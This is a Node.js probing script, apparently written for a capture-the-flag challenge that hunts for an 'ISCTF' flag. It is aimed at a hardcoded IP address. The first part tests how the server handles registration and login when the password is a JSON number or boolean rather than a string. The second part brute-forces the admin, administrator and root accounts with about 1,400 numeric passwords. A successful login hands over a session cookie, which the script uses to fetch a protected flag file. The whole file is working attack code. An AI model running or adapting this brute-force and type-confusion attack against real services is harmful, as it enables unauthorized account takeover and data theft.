// probe72: 类型化口令（JSON number/boolean）—— 之前只测过 string 类型，这是真实的测试缺口
import http from 'node:http';

const HOST = '110.42.47.164';
const PORT = Number(process.argv[2] || 32073);
const agent = new http.Agent({ keepAlive: true, maxSockets: 4 });

const raw = (path, { method = 'GET', headers = {}, body = null } = {}) =>
  new Promise((resolve) => {
    const req = http.request({ host: HOST, port: PORT, path, method, headers, agent }, (res) => {
      let d = '';
      res.on('data', (c) => (d += c));
      res.on('end', () => resolve({ s: res.statusCode, t: d, h: res.headers }));
    });
    req.on('error', (e) => resolve({ s: 0, t: 'ERR:' + e.code, h: {} }));
    if (body !== null) req.write(body);
    req.end();
  });

const post = (p, obj) => raw(p, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify(obj) });
const sidOf = (r) => { const m = (r.h['set-cookie'] || []).join(';').match(/sid=([0-9a-f]{32})/); return m ? m[1] : null; };
const meOf = async (sid) => (sid ? (await raw('/api/me', { headers: { cookie: `sid=${sid}` } })).t.trim() : '-');
const cosOf = async (sid) => (sid ? await raw('/cos/blog-assets-1250000000/flag-part2.txt', { headers: { cookie: `sid=${sid}` } }) : { s: 0, t: '' });

console.log('=== A. 注册/登录 类型化密码语义 ===');
for (const [label, pw] of [['number 2026', 2026], ['bool true', true], ['bool false', false], ['number 0', 0]]) {
  const name = 'typ' + Math.random().toString(36).slice(2, 8);
  const reg = await post('/api/register', { username: name, password: pw });
  const rsid = sidOf(reg);
  const l1 = await post('/api/login', { username: name, password: pw });
  const l2 = await post('/api/login', { username: name, password: String(pw) });
  console.log(`  pw=${label}  register=${reg.s} ${reg.t.slice(0, 50)} | login(same type)=${l1.s} | login(string)=${l2.s} | me=${await meOf(rsid)}`);
}

console.log('\n=== B. number 类型口令爆破预置账号 ===');
const nums = [];
for (let i = 0; i <= 300; i++) nums.push(i);
for (let i = 1000; i <= 2100; i++) nums.push(i);
for (const n of [1234, 12345, 123456, 1234567, 12345678, 123456789, 111111, 222222, 666666, 888888, 999999, 4321, 987654321, 20260101, 20250101, 20262026, 22026]) nums.push(n);
const targets = ['admin', 'administrator', 'root'];
let n = 0, hit = null;
for (const u of targets) {
  for (const p of nums) {
    const r = await post('/api/login', { username: u, password: p });
    n++;
    if (r.s === 200) {
      const sid = sidOf(r);
      const me = await meOf(sid);
      const cos = await cosOf(sid);
      console.log(`\n*** HIT ${u} / ${p} (number) -> me=${me} cos=${cos.s}/${cos.t.length}`);
      if (cos.t.includes('ISCTF')) console.log('\n%%%% FLAG %%%%\n' + cos.t);
      hit = { u, p };
      break;
    } else if (r.s !== 401) {
      console.log(`  non-401 ${u}/${p} -> ${r.s} ${r.t.slice(0, 60)}`);
    }
  }
  console.log(`  ${u}: ${nums.length} tried, hit=${hit ? JSON.stringify(hit) : 'none'}`);
  if (hit) break;
}
console.log(`\ntotal ${n} numeric-password attempts, hit=${JSON.stringify(hit)}`);
agent.destroy();
